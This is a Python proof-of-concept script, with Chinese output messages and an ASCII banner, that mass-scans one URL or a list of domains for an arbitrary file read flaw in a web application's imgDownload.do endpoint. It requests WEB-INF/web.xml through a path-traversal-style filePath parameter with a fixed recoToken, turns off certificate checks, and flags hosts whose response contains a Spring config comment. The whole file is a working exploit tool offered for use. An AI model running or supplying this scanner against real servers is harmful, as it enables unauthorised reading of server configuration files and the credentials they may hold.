import textwrap
import requests
import argparse
from multiprocessing.dummy import Pool
import urllib3

urllib3.disable_warnings()


def update(url):
    if 'http' not in url:
        return f'http://{url}'
    else:
        return url


def main(file):
    urls = []
    with open(file, 'r+') as f:
        for i in f.readlines():
            domain = i.strip()
            urls.append(update(domain))
    try:
        pool = Pool(30)
        pool.map(check, urls)
    except Exception as e:
        pass


def check(url):
    domain = update(url)
    domain_l = f'{domain}/manage/resourceUpload/imgDownload.do?filePath=/manage/WEB-INF/web.xml&recoToken=SGUsqvF7cVS'

    headers = {
        'User-Agent': 'Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)',
        'Connection': 'keep-alive',
        'Accept': '*/*'
    }

    response = requests.get(domain_l, headers=headers, verify=False, timeout=5)
    if response.status_code == 200 and '<!-- spring配置文件 -->' in response.text:
        print(f"[*]{domain}存在任意文件读取漏洞")
        print(f'地址是{domain_l}')
    else:
        print(f"[-]{domain}不存在任意文件读取漏洞")


if __name__ == '__main__':
    banner = '''
    _______________.___.    ____.
    \______   \__  |   |   |    |
     |       _//   |   |   |    |
     |    |   \\____   /\__|    |
     |____|_  // ______\________|
            \/ \/                
        '''
    print(banner)
    parser = argparse.ArgumentParser(formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent('使用说明: 将漏洞验证内容编写至POCS.py文件'))
    parser.add_argument("-u", dest="url", type=str, help="URL")
    parser.add_argument("-f", dest="file", type=str, help="FILE")
    args = parser.parse_args()
    if args.url:
        check(args.url)
    elif args.file:
        main(args.file)
    else:
        parser.print_help()